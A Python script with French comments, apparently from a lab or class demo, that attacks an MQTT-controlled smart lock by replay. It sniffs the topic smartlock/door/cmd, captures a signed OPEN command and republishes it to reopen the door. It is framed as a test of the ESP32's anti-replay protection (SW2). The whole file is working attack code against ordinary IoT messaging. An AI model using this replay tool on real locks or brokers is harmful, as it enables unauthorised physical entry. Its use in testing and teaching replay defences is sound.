#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SW2 - ATTAQUE par REJEU (replay), cote attaquant.

Scenario : l'attaquant est sur le reseau, ecoute le broker MQTT et capture une
commande d'ouverture SIGNEE que le Pi a envoyee au verrou (topic smartlock/door/cmd).
Il n'a PAS la cle HMAC, donc il ne peut pas forger de commande. Mais une commande
deja valide, REJOUEE telle quelle, rouvrirait la porte si rien ne la bloque.

C'est exactement ce que SW2 empeche cote ESP32 :
  - PROTECTION SW2 DESACTIVEE : le rejeu REOUVRE le verrou   (version vulnerable)
  - PROTECTION SW2 ACTIVE     : l'ESP32 refuse (SW2_REPLAY, compteur deja vu /
                                horodatage hors fenetre) -> alerte smartlock/alerts

Deux modes :
  1) sniff  : ecoute smartlock/door/cmd, capture la 1ere commande signee, puis la rejoue.
  2) replay : rejoue une commande signee donnee en clair (si tu l'as deja capturee).

Exemples :
  # capturer puis rejouer la prochaine ouverture signee (demo complete)
  python3 sw2_attack.py --broker 10.224.145.51 sniff

  # rejouer une commande deja connue
  python3 sw2_attack.py --broker 10.224.145.51 replay "OPEN:7:1764400000:ab12...."

Dependance : paho-mqtt
"""
import argparse, sys, threading, time

import paho.mqtt.client as mqtt

TOPIC_CMD = "smartlock/door/cmd"


def _client():
    return mqtt.Client(mqtt.CallbackAPIVersion.VERSION2) if hasattr(mqtt, "CallbackAPIVersion") \
        else mqtt.Client()


def is_signed(payload):
    """Une commande signee n'est pas du JSON (ne commence pas par '{')."""
    return payload and not payload.lstrip().startswith("{") and payload.count(":") >= 3


def replay(broker, port, payload):
    c = _client()
    c.connect(broker, port, 30)
    c.loop_start()
    info = c.publish(TOPIC_CMD, payload, qos=1)
    info.wait_for_publish(5)
    c.loop_stop(); c.disconnect()
    print(f"[attaque] REJEU publie sur {TOPIC_CMD} : {payload}")
    print("[attaque] si SW2 est ACTIVE cote ESP32 -> refus (SW2_REPLAY) + alerte.")
    print("[attaque] si SW2 est DESACTIVEE        -> le verrou s'OUVRE (vulnerable).")


def sniff_then_replay(broker, port, timeout):
    captured = {"msg": None}
    done = threading.Event()

    def on_connect(c, u, flags, rc, props=None):
        c.subscribe(TOPIC_CMD, qos=1)
        print(f"[attaque] ecoute {TOPIC_CMD} sur {broker}:{port} ... (declenche une ouverture legitime)")

    def on_message(c, u, msg):
        payload = msg.payload.decode(errors="replace")
        if is_signed(payload):
            captured["msg"] = payload
            print(f"[attaque] CAPTURE d'une commande signee : {payload}")
            done.set()

    c = _client()
    c.on_connect = on_connect
    c.on_message = on_message
    c.connect(broker, port, 30)
    c.loop_start()
    ok = done.wait(timeout)
    c.loop_stop(); c.disconnect()
    if not ok:
        print(f"[attaque] rien de signe capture en {timeout}s "
              "(le dashboard envoie peut-etre du JSON non signe : lance sw2_cmd.py open).")
        return
    print("[attaque] attente 2s avant le rejeu ...")
    time.sleep(2)
    replay(broker, port, captured["msg"])


def main():
    ap = argparse.ArgumentParser(description="SW2 - attaque par rejeu d'une commande signee")
    ap.add_argument("--broker", default="127.0.0.1", help="IP du broker MQTT (le Pi)")
    ap.add_argument("--port", type=int, default=1883)
    sub = ap.add_subparsers(dest="mode", required=True)
    s = sub.add_parser("sniff", help="capturer puis rejouer la prochaine commande signee")
    s.add_argument("--timeout", type=int, default=60, help="duree d'ecoute (s)")
    r = sub.add_parser("replay", help="rejouer une commande signee donnee")
    r.add_argument("payload", help='ex. "OPEN:7:1764400000:ab12..."')
    args = ap.parse_args()

    if args.mode == "sniff":
        sniff_then_replay(args.broker, args.port, args.timeout)
    else:
        replay(args.broker, args.port, args.payload)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        sys.exit(130)
